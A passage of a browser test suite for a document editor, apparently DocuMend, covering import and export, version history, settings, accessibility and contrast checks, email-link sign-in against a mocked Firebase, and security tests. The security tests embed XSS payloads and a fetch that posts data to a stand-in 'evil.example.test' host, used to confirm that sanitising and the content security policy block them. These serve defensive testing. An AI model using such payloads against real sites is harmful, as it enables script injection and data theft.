    await page.sees('The original file was not changed');
  }

  member('a Word file keeps its headings, lists, table, link and picture', async (page) => {
    const picture = `data:image/png;base64,${PNG.toString('base64')}`;
    await page.edit(await page.seed('Full', `<h1>Results</h1><h2>First part</h2><p>See <a href="https://example.test/">this page</a>.</p><ol><li><p>one</p></li><li><p>two</p></li></ol><table><tbody><tr><th><p>Year</p></th><th><p>Count</p></th></tr><tr><td><p>2024</p></td><td><p>40</p></td></tr></tbody></table><p><img src="${picture}" alt="A dot"></p><p>The end.</p>`));
    await page.click('[title="Download as a Word file"]');
    await importing(page, 'Came back.docx', await page.download('Full.docx'));
    const content = await page.run(async () => {
      const { getDocument, listDocuments } = window.parts('storage/documents');
      return (await getDocument((await listDocuments()).find(({ title }) => title === 'Came back').id)).content;
    });
    for (const part of [/<h1[^>]*>Results<\/h1>/, /<h2[^>]*>First part<\/h2>/, /<a [^>]*href="https:\/\/example\.test\/?"[^>]*>this page<\/a>/, /<ol[^>]*>.*one.*two.*<\/ol>/s, /<table.*Year.*Count.*2024.*40.*<\/table>/s, /<img [^>]*src="data:image\//, /The end\./]) assert.match(content, part);
  });

  member('a file with an Urdu name, and the same file twice', async (page) => {
    await importing(page, `${URDU}.txt`, 'یہ پہلا جملہ ہے۔');
    await importing(page, `${URDU}.txt`, 'یہ پہلا جملہ ہے۔');
    const all = await page.run(async () => {
      const { getDocument, listDocuments } = window.parts('storage/documents');
      return Promise.all((await listDocuments()).map(async ({ id }) => { const { title, content } = await getDocument(id); return [title, content.replace(/<[^>]+>/g, '')]; }));
    });
    assert.equal(all.length, 2);
    for (const [title, text] of all) {
      assert.ok(title.startsWith(URDU), title);
      assert.equal(text, 'یہ پہلا جملہ ہے۔');
    }
  });

  member('a thesis of more than eighty pages opens, and typing in it stays quick', async (page) => {
    const paragraph = 'The households in this district were visited once by trained volunteers who recorded the source of drinking water and its cost. ';
    const thesis = Array.from({ length: 90 }, (_, at) => `# Section ${at + 1}\n\n${Array(5).fill(paragraph.repeat(4)).join('\n\n')}`).join('\n\n');
    await importing(page, 'Thesis.md', thesis);
    const id = await page.run(async () => (await window.parts('storage/documents').listDocuments())[0].id);
    assert.ok((await stored(page, id)).wordCount > 30000);
    await page.edit(id);
    await page.waitFor(() => /Section 90/.test(document.querySelector('.ProseMirror').innerText));
    await page.click('.ProseMirror h1');
    const took = [];
    for (const letter of ' and now some more words here') {
      const start = Date.now();
      await page.press(letter);
      await page.run(() => new Promise((resolve) => { requestAnimationFrame(() => resolve()); }));
      took.push(Date.now() - start);
    }
    const middle = took.sort((a, b) => a - b)[Math.floor(took.length / 2)];
    assert.ok(middle < 400, `a letter took ${middle} ms`);
    await saved(page);
    assert.match((await stored(page, id)).content, /and now some more words here/);
  }, { timeout: 180000 });

  member('the print window holds the document and nothing of the page around it', async (page) => {
    await page.edit(await page.seed('Printed', '<h1>Results</h1><p>We asked forty people.</p><hr><p>On the next page.</p>'));
    await page.run(() => {
      window.printed = [];
      new MutationObserver((changes) => changes.flatMap(({ addedNodes }) => [...addedNodes]).filter(({ tagName }) => tagName === 'IFRAME').forEach((frame) => {
        frame.contentWindow.print = () => window.printed.push(frame.contentDocument.documentElement.outerHTML);
      })).observe(document.body, { childList: true });
    });
    await file(page, '.editor-file-menu [aria-haspopup="menu"]');
    await page.click('PDF');
    await page.waitFor(() => window.printed.length === 1);
    const html = await page.run(() => window.printed[0]);
    const body = html.slice(html.indexOf('<body>'));
    assert.match(body, /Results.*We asked forty people\..*On the next page\./s);
    assert.doesNotMatch(body, /<(button|nav|aside|input|script)/);
    assert.match(html, /page-break-after|break-after/);
    assert.match(html, /<title>Printed<\/title>/);
  });

  member('a name with signs no file may have is saved under a safe one', async (page) => {
    const id = await page.seed('A/B: draft?', '<p>Words.</p>');
    await page.edit(id);
    await page.click('[title="Download as a Word file"]');
    await page.sees('A/B');
    const name = await page.run(() => window.parts('storage/documents') && 'A/B: draft?'.replace(/[\\/:*?"<>|]+/g, ' ').replace(/\s+/g, ' ').trim());
    const got = await Promise.race([`${name}.docx`, 'A-B- draft-.docx', 'A_B_ draft_.docx', 'A B draft.docx'].map((one) => page.download(one)));
    assert.ok(got.length > 1000);
    await file(page, 'Rename…');
    await page.waitFor(() => document.querySelector('[role="dialog"] input'));
    await page.type('New name'); // the old one is selected, so typing replaces it
    await page.press('Enter');
    await page.waitFor(async (doc) => (await window.parts('storage/documents').getDocument(doc)).title === 'New name', id);
  });

  member('an old version can be read but not changed, and saved as a text file', async (page) => {
    const id = await page.seed('Chapter one', '<p>The old words.</p>');
    await page.run(async (doc) => {
      await window.parts('storage/versions').createVersion(doc, { label: 'First draft' });
      await window.parts('storage/documents').updateDocument(doc, { content: '<p>The new words.</p>' });
    }, id);
    await page.go(`/version?doc=${id}`);
    await page.sees('First draft');
    const at = await page.run(() => [...document.querySelectorAll('.history-version-card')].findIndex((node) => /First draft/.test(node.innerText)));
    await page.click('.history-version-actions button[title^="Preview"]', { nth: at });
    await page.sees('Read-only preview');
    assert.match(await page.run(() => document.querySelector('.history-preview-body').innerText), /The old words\./);
    assert.equal(await page.run(() => document.querySelectorAll('.history-preview-paper [contenteditable="true"], .history-preview-paper input, .history-preview-paper textarea').length), 0);
    await page.click('Close preview');
    const name = await page.run((nth) => document.querySelectorAll('.history-version-card')[nth].querySelector('strong').innerText, at);
    await page.click('.history-version-actions button[title^="Download"]', { nth: at });
    assert.equal((await page.download(`Chapter one ${name}.txt`)).toString().replace(/^\uFEFF/, '').trim(), 'The old words.');
    assert.match((await stored(page, id)).content, /The new words/);
  });

  member('while writing, an automatic version is kept about every ten minutes', async (page) => {
    const id = await page.seed('A', '<p>Start.</p>');
    await page.edit(id);
    const versions = () => page.run(async (doc) => (await window.parts('storage/versions').listVersions(doc)).filter(({ kind }) => kind === 'auto').length, id);
    const write = async (words) => { await page.click('.ProseMirror'); await page.press('Control+End').catch(() => {}); await page.type(words); await saved(page); };
    await write(' One.');
    await page.waitFor(async (doc) => (await window.parts('storage/versions').listVersions(doc)).length === 1, id);
    await write(' Two.');
    assert.equal(await versions(), 1, 'not again a moment later');
    await page.run(async (doc) => { // eleven minutes go by
      const { db } = window.parts('storage/db');
      await db.versions.where('docId').equals(doc).modify((version) => { version.createdAt -= 11 * 60 * 1000; });
    }, id);
    await write(' Three.');
    await page.waitFor(async (doc) => (await window.parts('storage/versions').listVersions(doc)).length === 2, id);
  });
});

/* ---------------------------------------------------------------------------
   Settings, plans and storage
   ------------------------------------------------------------------------- */

describe('settings, plans and storage', { concurrency: 4 }, () => {
  member('every switch in Settings is as it was left, after a reload', async (page) => {
    const open = async () => {
      await page.go('/settings');
      await page.click('Checks & storage');
      await page.waitFor(() => document.querySelectorAll('.set-v2-switch input').length > 5);
    };
    const read = () => page.run(() => [...document.querySelectorAll('.set-v2-switch')].map((node) => [node.innerText.trim(), node.querySelector('input').checked]));
    await open();
    const before = await read();
    // The two that need the network ask for something else first; they have tests of their own.
    const plain = before.map(([name]) => name).filter((name) => !/different words|online/i.test(name));
    const changed = before.map(([name, on]) => [name, plain.includes(name) ? !on : on]);
    const pressAll = async () => {
      for (const name of plain) await page.run((label) => [...document.querySelectorAll('.set-v2-switch')].find((node) => node.innerText.trim() === label).querySelector('input').click(), name);
    };
    /** The screen shows what is stored, a moment after it is. Says which switch is wrong if it never does. */
    const shows = async (wanted) => {
      await page.waitFor((all) => JSON.stringify([...document.querySelectorAll('.set-v2-switch')].map((node) => [node.innerText.trim(), node.querySelector('input').checked])) === all, JSON.stringify(wanted)).catch(() => {});
      assert.deepEqual(await read(), wanted);
    };
    await pressAll();
    await shows(changed);
    await page.reload();
    await open();
    await shows(changed);
    await pressAll();
    await shows(before);
    await page.reload();
    await open();
    await shows(before);
  });

  member('Features: the search finds, and a switch there is the switch in Settings', async (page) => {
    await visit(page, '/features');
    const cards = () => page.run(() => document.querySelectorAll('.feat-card').length);
    const all = await cards();
    await page.fill('.feat-search-box input', 'contradiction');
    await page.waitFor((count) => { const now = document.querySelectorAll('.feat-card').length; return now > 0 && now < count; }, all);
    await page.fill('.feat-search-box input', 'zzzz');
    await page.sees('Nothing here matches that.');
    await page.fill('.feat-search-box input', '');
    await page.waitFor((count) => document.querySelectorAll('.feat-card').length === count, all);
    const muted = () => page.run(async () => (await window.parts('settings/preferences').getPreference('mutedChecks')).length);
    const before = await muted();
    await page.click('.feat-switch');
    await page.waitFor(async (count) => (await window.parts('settings/preferences').getPreference('mutedChecks')).length > count, before);
    await page.go('/settings');
    await page.click('Checks & storage');
    await page.waitFor(() => [...document.querySelectorAll('.set-v2-switch input')].some((node) => !node.checked));
  });

  member('Plans: annual prices differ, and a paid plan says, in words that can be read, that it is still to come', async (page) => {
    await visit(page, '/pricing');
    await page.sees('This is your plan');
    const prices = () => page.run(() => document.querySelector('.pricing-plans').innerText.match(/\$\s*\d+/g).join());
    await page.run(() => document.querySelectorAll('.pricing-billing-toggle button')[0].click());
    const monthly = await prices();
    await page.run(() => document.querySelectorAll('.pricing-billing-toggle button')[1].click());
    await page.waitFor((old) => document.querySelector('.pricing-plans').innerText.match(/\$\s*\d+/g).join() !== old, monthly);
    for (const theme of ['dark', 'light']) {
      if (theme === 'light') await page.click('Dark mode');
      for (const [button, plan] of [['Move to Premium', 'Premium'], ['Talk to us', 'Enterprise']]) {
        await page.click(button);
        await page.sees(`${plan} is planned for a future release.`);
        const ratio = await page.run(() => {
          const { color, backgroundColor } = getComputedStyle(document.querySelector('.pricing-toast'));
          const read = (paint) => paint.match(/[\d.]+/g).map(Number);
          if ((read(backgroundColor)[3] ?? 1) < 1) return 0; // the page shows through it
          const light = (paint) => read(paint).slice(0, 3).map((part) => { const c = part / 255; return c <= 0.03928 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4; }).reduce((sum, part, at) => sum + part * [0.2126, 0.7152, 0.0722][at], 0);
          const [a, b] = [light(color), light(backgroundColor)].sort((x, y) => y - x);
          return (a + 0.05) / (b + 0.05);
        });
        assert.ok(ratio >= 4.5, `${plan}, ${theme}: ${ratio}`);
      }
    }
    assert.equal(await page.run(() => document.querySelectorAll('input[autocomplete^="cc"], input[name*="card" i], iframe').length), 0);
    assert.equal(await page.run(() => window.parts('plans/limits').getCurrentTier()), 'BASIC');
  });

  member('Storage: a picture makes the size grow, and Clear takes only automatic versions older than 30 days', async (page) => {
    const id = await page.seed('A', '<p>Small.</p>');
    const size = () => page.run(async () => (await window.parts('storage/quota').getStorageReport()).documentsBytes);
    const before = await size();
    await page.run(async (doc) => {
      await window.parts('storage/documents').updateDocument(doc, { content: `<p><img src="data:image/png;base64,${'A'.repeat(200000)}"></p>` });
    }, id);
    assert.ok(await size() > before + 190000);
    await page.run(async (doc) => {
      const { createVersion, listVersions } = window.parts('storage/versions');
      const { db } = window.parts('storage/db');
      for (const [kind, label, days] of [['auto', 'old automatic', 31], ['auto', 'new automatic', 5], ['manual', 'old by hand', 90]]) {
        await createVersion(doc, { kind, label });
        const newest = (await listVersions(doc)).find((version) => version.label === label);
        await db.versions.update(newest.id, { createdAt: Date.now() - days * 864e5 });
      }
    }, id);
    await page.go('/storage');
    await page.click('Clear old automatic saves');
    await page.sees('1 old auto-saved version removed');
    const left = await page.run(async (doc) => (await window.parts('storage/versions').listVersions(doc)).map(({ label }) => label).sort(), id);
    assert.deepEqual(left, ['new automatic', 'old by hand']);
  });
});

/* ---------------------------------------------------------------------------
   Phones, zoom, light and dark, the keyboard
   ------------------------------------------------------------------------- */

describe('phones, zoom, light and dark', { concurrency: 4 }, () => {
  /** What sticks out to the right, and which buttons lie outside the screen where nothing scrolls to them. */
  const tooWide = (page) => page.run(async () => {
    const over = () => document.documentElement.scrollWidth - document.documentElement.clientWidth;
    for (let tries = 0; tries < 20 && over() > 1; tries += 1) await new Promise((resolve) => { setTimeout(resolve, 50); });
    if (over() > 1) return `${over()}px too wide`;
    const lost = [...document.querySelectorAll('main button, main a, main input')].filter((node) => {
      const box = node.getBoundingClientRect();
      if (!box.width || !box.height || getComputedStyle(node).visibility === 'hidden') return false;
      if (box.left < innerWidth - 2 && box.right > 2) return false;
      for (let up = node.parentElement; up; up = up.parentElement) if (/auto|scroll/.test(getComputedStyle(up).overflowX) && up.scrollWidth > up.clientWidth) return false;
      return true;
    });
    return lost.length ? `out of reach: ${lost.map((node) => node.ariaLabel || node.innerText).join(', ')}` : '';
  });

  /** Buttons whose few words break, or whose icon does not stand beside them. Tiles are laid out in a column on purpose. */
  const inTwoRows = (page) => page.run(() => {
    const rows = [...document.querySelectorAll('main button, main a')].filter((node) => {
      const { display, flexDirection } = getComputedStyle(node);
      const words = node.innerText.trim();
      if (!words || words.length > 28 || !node.offsetWidth || display === 'grid' || flexDirection === 'column') return false;
      const lines = [];
      const walker = document.createTreeWalker(node, NodeFilter.SHOW_TEXT);
      while (walker.nextNode()) {
        const range = document.createRange();
        range.selectNodeContents(walker.currentNode);
        const boxes = [...range.getClientRects()].filter(({ width }) => width > 1);
        if (boxes.some(({ top }) => top >= boxes[0].bottom)) return true;
        lines.push(...boxes);
      }
      const icon = node.querySelector('svg')?.getBoundingClientRect();
      return Boolean(icon?.width) && !lines.some(({ top, bottom }) => top < icon.bottom && bottom > icon.top);
    });
    return rows.length ? `in two rows: ${rows.map((node) => node.innerText.replace(/\s+/g, ' ')).join(', ')}` : '';
  });

  member('no page is cut off and no button breaks into two rows, on small screens and with the browser zoomed to 150% and 200%', async (page) => {
    await page.seed(`${LONG_NAME} and on`, '<h1>One</h1><p>Some words.</p>');
    const wrong = [];
    for (const [what, width, height] of [['small phone', 320, 640], ['phone on its side', 812, 375], ['small laptop', 1024, 700], ['150%', 960, 600], ['200%', 720, 450]]) {
      await page.resize(width, height);
      for (const address of PAGES) {
        await visit(page, address);
        for (const fault of [await tooWide(page), await inTwoRows(page)]) if (fault) wrong.push(`${address}, ${what}: ${fault}`);
      }
    }
    assert.deepEqual(wrong, []);
  }, { timeout: 180000 });

  member('writing on a phone: every tab can be reached, and the line stays above the keyboard', async (page) => {
    const id = await page.seed('A', `${'<p>A line of text.</p>'.repeat(30)}<p>The last line</p>`);
    await page.resize(375, 780);
    await page.go(`/editor?doc=${id}`);
    await page.waitFor(() => document.querySelector('.ProseMirror[contenteditable="true"]')?.innerText.includes('The last line'));
    for (const name of ['Insert', 'Layout', 'Home']) {
      await tab(page, name);
      await page.waitFor((label) => document.querySelector('.editor-toolkit').ariaLabel === `${label} ribbon`, name);
    }
    await page.select('last');
    await page.click('[aria-label="Bold (Ctrl+B)"]');
    await page.waitFor(() => document.querySelector('.ProseMirror strong')?.innerText === 'last');
    await page.select('last');
    await page.press('End');
    await page.resize(375, 420); // the keyboard takes the lower half
    await page.type(' typed on a phone');
    await page.waitFor(() => {
      const { top, bottom } = [...document.querySelectorAll('.ProseMirror p')].at(-1).getBoundingClientRect();
      return top >= 0 && bottom <= innerHeight;
    });
    await saved(page);
    assert.match((await stored(page, id)).content, /typed on a phone/);
  });

  member('importing a file and adding a photo on a phone', async (page) => {
    await page.resize(375, 780);
    await page.go('/upload');
    await page.waitFor(() => document.querySelector('input[type=file]'));
    await page.attach('input[type=file]', await app.makeFile('From phone.txt', 'Words from the phone.'));
    await page.sees('ready to import');
    await page.click('Import document');
    await page.sees('The original file was not changed');
    const id = await page.run(async () => (await window.parts('storage/documents').listDocuments())[0].id);
    await page.go(`/editor?doc=${id}`);
    await page.waitFor(() => document.querySelector('.ProseMirror[contenteditable="true"]')?.innerText.includes('from the phone'));
    // A photo the size a camera makes: twelve million dots.
    const photo = await page.run(async () => {
      const canvas = new OffscreenCanvas(4000, 3000);
      const pen = canvas.getContext('2d');
      for (let i = 0; i < 400; i += 1) { pen.fillStyle = `hsl(${i * 7} 60% 50%)`; pen.fillRect((i % 20) * 200, Math.floor(i / 20) * 150, 200, 150); }
      const blob = await canvas.convertToBlob({ type: 'image/jpeg', quality: 0.9 });
      const bytes = new Uint8Array(await blob.arrayBuffer());
      let text = '';
      for (const byte of bytes) text += String.fromCharCode(byte);
      return btoa(text);
    });
    await page.attach('input[type=file][accept*="image"]', await app.makeFile('photo.jpg', Buffer.from(photo, 'base64')));
    await page.waitFor(() => document.querySelector('.ProseMirror img')?.naturalWidth > 0);
    const { width, length } = await page.run(() => { const node = document.querySelector('.ProseMirror img'); return { width: node.naturalWidth, length: node.src.length }; });
    assert.ok(width < 4000, `kept ${width} dots wide`);
    assert.ok(length < 3e6, `${length} letters long`);
  });

  member('every page follows the theme, all text can be read, in light and in dark, and an open list looks like its box', async (page) => {
    await page.seed('Chapter one', '<h1>One</h1><p>The sample has 40 students. The sample has 50 students.</p>');
    const faint = [];
    for (const theme of ['dark', 'light']) {
      if (theme === 'light') { await page.go('/dashboard'); await page.click('Dark mode'); }
      for (const [address, opener] of [...PAGES.map((name) => [name]), ...DIALOGS]) {
        await visit(page, address);
        if (opener) await page.click(opener);
        await page.run(() => new Promise((resolve) => { setTimeout(resolve, 900); })); // until it has come up
        faint.push(...(await page.run(() => {
          const pen = new OffscreenCanvas(1, 1).getContext('2d', { willReadFrequently: true });
          const read = (color) => { pen.clearRect(0, 0, 1, 1); pen.fillStyle = color; pen.fillRect(0, 0, 1, 1); const [r, g, b, a] = pen.getImageData(0, 0, 1, 1).data; return [r, g, b, a / 255]; };
          const over = (top, below) => top.slice(0, 3).map((part, at) => part * top[3] + below[at] * (1 - top[3]));
          const light = (color) => { const [r, g, b] = color.map((part) => { const c = part / 255; return c <= 0.03928 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4; }); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
          const found = [];
          const seen = new Set();
          const dialog = document.querySelector('.ask-dialog .dash-modal, [role="dialog"]');
          if ([...document.querySelectorAll('.dash-shell')].some((shell) => getComputedStyle(shell).accentColor === 'auto')) found.push('tick boxes in the browser’s own colour');
          for (const box of document.querySelectorAll('.dash-shell.dash-dark main, .dash-shell.dash-dark main *')) { // the page you write on stays white
            const { width, height } = box.getBoundingClientRect();
            const paint = read(getComputedStyle(box).backgroundColor);
            if (width * height > innerWidth * innerHeight * 0.2 && paint[3] === 1 && light(paint) > 0.4 && !box.closest('.editor-paper')) found.push(`light in the dark: .${String(box.className).split(' ')[0]}`);
          }
          if (document.querySelector('.dash-shell') && getComputedStyle(document.documentElement).scrollbarColor === 'auto') found.push('a scroll bar in the browser’s own colour');
          for (const box of document.querySelectorAll('select')) {
            const [own, list] = [getComputedStyle(box), getComputedStyle(box, '::picker(select)')];
            const name = box.id || box.ariaLabel || 'the document’s name';
            if (own.appearance !== 'base-select') found.push(`the browser’s own list: ${name}`);
            else if (box.closest('.editor-topbar')) { if (read(list.backgroundColor)[3] < 1) found.push('a list that can be seen through'); } // a name without a box
            else for (const part of ['backgroundColor', 'borderTopColor', 'borderTopWidth', 'borderTopLeftRadius', 'color', 'fontSize']) if (own[part] !== list[part]) found.push(`${name}, open: another ${part}`);
          }
          if (dialog && (light(read(getComputedStyle(dialog).backgroundColor)) < 0.2) !== Boolean(document.querySelector('.dash-dark'))) found.push('a dialog of the other theme');
          const walker = document.createTreeWalker(document.querySelector('#root'), NodeFilter.SHOW_TEXT);
          while (walker.nextNode()) {
            const node = walker.currentNode.parentElement;
            const words = walker.currentNode.data.trim();
            if (words.length < 2 || seen.has(node) || node.closest('.dash-sr, option, [aria-hidden="true"], :disabled, svg, .sr-only')) continue;
            seen.add(node);
            const box = node.getBoundingClientRect();
            const style = getComputedStyle(node);
            if (!box.width || !box.height || style.visibility === 'hidden') continue;
            const layers = [];
            let known = true;
            let opacity = 1;
            for (let up = node; up; up = up.parentElement) {
              const own = getComputedStyle(up);
              opacity *= Number(own.opacity);
              if (own.backgroundImage !== 'none' || own.backdropFilter !== 'none') { known = false; break; } // a gradient or a picture: judged by eye
              const paint = read(own.backgroundColor);
              if (paint[3] > 0) layers.push(paint);
              if (paint[3] === 1) break;
            }
            if (!known || opacity < 0.99) continue;
            const ground = layers.reverse().reduce((below, layer) => over(layer, below), [255, 255, 255]);
            const ink = over(read(style.color), ground);
            const [a, b] = [light(ink), light(ground)].sort((x, y) => y - x);
            const ratio = (a + 0.05) / (b + 0.05);
            const size = parseFloat(style.fontSize);
            const large = size >= 24 || (size >= 18.66 && Number(style.fontWeight) >= 700);
            if (ratio < (large ? 3 : 4.5)) found.push(`${ratio.toFixed(1)} “${words.slice(0, 30)}” .${String(node.className).split(' ')[0] || node.tagName}`);
          }
          return found;
        })).map((what) => `${address}, ${theme}: ${what}`));
        if (opener) await page.press('Escape');
      }
    }
    assert.deepEqual(faint, []);
  }, { timeout: 180000 });

  member('with the Tab key alone, you always see where you are', async (page) => {
    await page.seed('Chapter one', '<p>Words.</p>');
    const unseen = [];
    for (const address of ['/dashboard', '/documents', '/create-document', '/settings', '/storage', '/upload', '/pricing', '/features']) {
      await visit(page, address);
      await page.run(() => { document.activeElement?.blur(); });
      for (let i = 0; i < 22; i += 1) {
        await page.press('Tab');
        const what = await page.run(() => {
          const node = document.activeElement;
          if (!node || node === document.body) return null;
          const look = (one) => { const { outlineStyle, outlineWidth, boxShadow, borderColor, backgroundColor } = getComputedStyle(one); return [outlineStyle !== 'none' && parseFloat(outlineWidth) > 0, `${boxShadow}|${borderColor}|${backgroundColor}`]; };
          const around = [node, node.parentElement, node.closest('label'), node.nextElementSibling].filter(Boolean);
          const focused = around.map(look);
          if (focused.some(([outline]) => outline)) return null;
          node.blur();
          const without = around.map(look);
          node.focus();
          return focused.some(([, style], at) => style !== without[at][1]) ? null : `${node.tagName} ${node.ariaLabel || node.innerText || node.id}`.slice(0, 60);
        });
        if (what) unseen.push(`${address}: ${what}`);
      }
    }
    assert.deepEqual([...new Set(unseen)], []);
  });
});

/* ---------------------------------------------------------------------------
   The emailed link, with a made-up Firebase
   ------------------------------------------------------------------------- */

describe('signing in with a link from an email', { concurrency: 4 }, () => {
  const google = makeSigner('key-1');
  const realFetch = globalThis.fetch;
  globalThis.fetch = (address, options) => (String(address).startsWith('https://www.googleapis.com/')
    ? Promise.resolve(new Response(JSON.stringify({ [google.kid]: google.certificate })))
    : realFetch(address, options));

  /** Firebase as this page sees it: it "sends" links, and each works once. */
  async function firebase(page, mails = []) {
    const used = new Set();
    await page.standIn('https://identitytoolkit.googleapis.com/*', ({ url, body }) => {
      const sent = body ? JSON.parse(body) : {};
      if (url.includes('sendOobCode') && !sent.email.includes('@')) return { status: 400, json: { error: { code: 400, message: 'INVALID_EMAIL' } } };
      if (url.includes('sendOobCode')) { mails.push(sent); return { email: sent.email }; }
      if (url.includes('signInWithEmailLink')) {
        if (sent.email === 'somebody.else@example.test') return { status: 400, json: { error: { code: 400, message: 'INVALID_EMAIL' } } };
        if (used.has(sent.oobCode)) return { status: 400, json: { error: { code: 400, message: 'INVALID_OOB_CODE' } } };
        used.add(sent.oobCode);
        const now = Math.floor(Date.now() / 1000);
        const localId = `uid-${sent.email}`;
        const idToken = google.token({ iss: `https://securetoken.google.com/${FIREBASE_PROJECT}`, aud: FIREBASE_PROJECT, iat: now - 5, exp: now + 3600, sub: localId, user_id: localId, email: sent.email, email_verified: true, firebase: { sign_in_provider: 'password' } });
        return { idToken, refreshToken: 'made-up', expiresIn: '3600', localId, email: sent.email, isNewUser: true };
      }
      if (url.includes('accounts:lookup')) return { users: [{ localId: 'someone', emailVerified: true }] };
      return {};
    });
    return mails;
  }
  const link = (code) => `/finish-sign-in?apiKey=only-for-the-tests&mode=signIn&oobCode=${code}&lang=en`;

  visitor('asked for on the sign-in page, the link opens the workspace; a second time it says it was used', async (page) => {
    const mails = await firebase(page);
    await page.open('/login');
    await page.click('Get a sign-in link by email');
    await page.fill('#social-email', 'not an address');
    await page.press('Enter');
    await page.sees('That email address does not look right.');
    await page.fill('#social-email', 'link@example.test');
    await page.press('Enter');
    await page.waitFor(() => localStorage.getItem('documend.signInEmail'));
    assert.deepEqual([mails[0].email, mails[0].requestType], ['link@example.test', 'EMAIL_SIGNIN']);
    assert.ok(mails[0].continueUrl.endsWith('/finish-sign-in'));
    await page.open(link('one'));
    await page.at('/dashboard');
    await page.sees('Documents finished');
    assert.equal(await page.run(() => location.search), '', 'the code is not left in the address');

    await page.run(() => { localStorage.setItem('documend.signInEmail', 'link@example.test'); });
    await page.open(link('one'));
    await page.sees('That link did not work');
    await page.sees('already been used');
    await page.click('Back to sign in');
  });

  visitor('opened on another device, it asks which address it was sent to, until it is the right one', async (page) => {
    await firebase(page);
    await page.open('/login');
    await page.open(link('two'));
    await page.sees('Confirm your email address');
    await page.type('not an address'); // the cursor is in the field already
    await page.press('Enter');
    await page.sees('does not look like an email address');
    await page.fill('[type="email"]', 'somebody.else@example.test');
    await page.press('Enter');
    await page.sees('sent to another address');
    await page.fill('[type="email"]', 'other.device@example.test');
    await page.press('Enter');
    await page.at('/dashboard');
    assert.equal(await page.run(() => window.parts('storage/db') && document.body.innerText.includes('Other')), true, 'the name comes from the address');
  });

  member('Forgot password: the link leads to a page for a new one, which does not ask for the old', async (page, open) => {
    // This account has proved its address before, so its password counts.
    const { email } = page.account;
    await app.api.database.user.updateMany({ where: { email }, data: { emailVerified: true } });
    const forgetful = await open('person');
    const mails = await firebase(forgetful);
    await forgetful.open('/forgot-password');
    await forgetful.fill('#reset-email', email);
    await forgetful.press('Enter');
    await forgetful.waitFor(() => localStorage.getItem('documend.signInEmail'));
    assert.equal(mails[0].email, email);
    await forgetful.open(link('three'));
    await forgetful.at('/set-password');
    assert.equal(await forgetful.run(() => document.querySelectorAll('input[autocomplete="current-password"]').length), 0);
    await forgetful.fill('[autocomplete="new-password"]', 'the new password');
    await forgetful.press('Tab', 2);
    await forgetful.type('the new password');
    await forgetful.press('Enter');
    await forgetful.sees('Password saved');
    const tryIt = async (password) => (await fetch(`${app.api.url}/auth/login`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ email, password }) })).status;
    assert.deepEqual([await tryIt('the new password'), await tryIt(page.account.password)], [200, 401]);
  });

  visitor('when Google cannot be reached, the sign-in page stays and says so', async (page) => {
    await page.open('/login');
    await page.click('Continue with your Google account');
    await page.waitFor(() => document.querySelector('.login-social-note').innerText.length > 10);
    assert.equal(await page.run(() => location.pathname), '/login');
    assert.doesNotMatch(await page.run(() => document.querySelector('.login-social-note').innerText), /auth\/|firebase/i);
  });
});

/* ---------------------------------------------------------------------------
   Guarding the page
   ------------------------------------------------------------------------- */

describe('code hidden in what people bring in', { concurrency: 4 }, () => {
  member('a Word, text or Markdown file with code in it brings only words', async (page) => {
    const nasty = '# Title <img src=x onerror="window.hacked=1">\n\n[press me](javascript:window.hacked=1) <script>window.hacked=1</script>\n\n<svg onload="window.hacked=1"></svg>\n\n![x](https://tracker.example.test/seen.png)';
    for (const name of ['nasty.md', 'nasty.txt']) {
      await page.go('/dashboard');
      await page.go('/upload');
      await page.waitFor(() => document.querySelector('input[type=file]'));
      await page.attach('input[type=file]', await app.makeFile(name, nasty));
      await page.sees('ready to import');
      await page.click('Import document');
      await page.sees('The original file was not changed');
    }
    for (const { id } of await page.run(async () => (await window.parts('storage/documents').listDocuments()).map(({ id: doc }) => ({ id: doc })))) {
      await editNext(page, id);
      await page.sees('Title');
      const found = await page.run(() => [...document.querySelectorAll('.ProseMirror *')].filter((node) => /^(script|svg|iframe)$/i.test(node.tagName) || node.getAttributeNames().some((name) => name.startsWith('on')) || /^javascript/i.test(node.getAttribute('href') ?? '') || /^http/.test(node.getAttribute('src') ?? '')).map((node) => node.outerHTML));
      assert.deepEqual(found, []);
    }
    assert.equal(await page.run(() => window.hacked), undefined);
    assert.ok(!page.requests.some(({ url }) => url.includes('tracker.example.test')));
  });

  member('the page itself refuses code and addresses that are not DocuMend’s own', async (page) => {
    await visit(page, '/documents');
    const { ran, reached, kept } = await page.run(async () => {
      const refused = [];
      document.addEventListener('securitypolicyviolation', ({ effectiveDirective }) => refused.push(effectiveDirective));
      const script = document.createElement('script');
      script.textContent = 'window.hacked = 1';
      document.body.append(script);
      const picture = document.createElement('div');
      picture.innerHTML = '<img src="x:" onerror="window.hacked = 2">';
      document.body.append(picture);
      const answer = await fetch('https://evil.example.test/collect', { method: 'POST', body: 'text', mode: 'no-cors' }).then(() => 'sent', () => 'refused');
      await new Promise((resolve) => { setTimeout(resolve, 200); });
      script.remove();
      picture.remove();
      return { ran: window.hacked ?? null, reached: answer, kept: refused };
    });
    assert.equal(ran, null);
    assert.equal(reached, 'refused');
    assert.ok(kept.some((what) => what.startsWith('script-src')) && kept.includes('connect-src'), kept.join(', ') || 'nothing was refused by the page');
  });

  member('no page of DocuMend breaks its own rules', async (page) => {
    await page.run(() => { window.refused = []; document.addEventListener('securitypolicyviolation', ({ effectiveDirective, blockedURI }) => window.refused.push(`${location.pathname}: ${effectiveDirective} ${blockedURI}`)); });
    const id = await page.seed('A', `<h1>One</h1><p style="text-align: center">Words <span style="color: #b3402a">in red</span></p><p><img src="data:image/png;base64,${PNG.toString('base64')}"></p>`);
    for (const address of [...PAGES, `/share?doc=${id}`, `/version?doc=${id}`]) {
      await visit(page, address.split('?')[0]);
      await page.go(address);
    }
    await page.edit(id);
    await page.waitFor(() => /Engine ready/.test(document.querySelector('.editor-statusbar')?.innerText ?? ''));
    await page.click('[title="Download as a Word file"]');
    await page.download('A.docx');
    assert.deepEqual(await page.run(() => window.refused), []);
    assert.ok(await page.run(() => document.querySelector('meta[http-equiv="Content-Security-Policy"]')), 'there are rules');
  });

  visitor('the built site names no place in the source that only the makers should see', async () => {
    const index = await readFile(`${app.outDir}/index.html`, 'utf8');
    assert.doesNotMatch(index, /sourceMappingURL|TODO|FIXME/);
  });
});
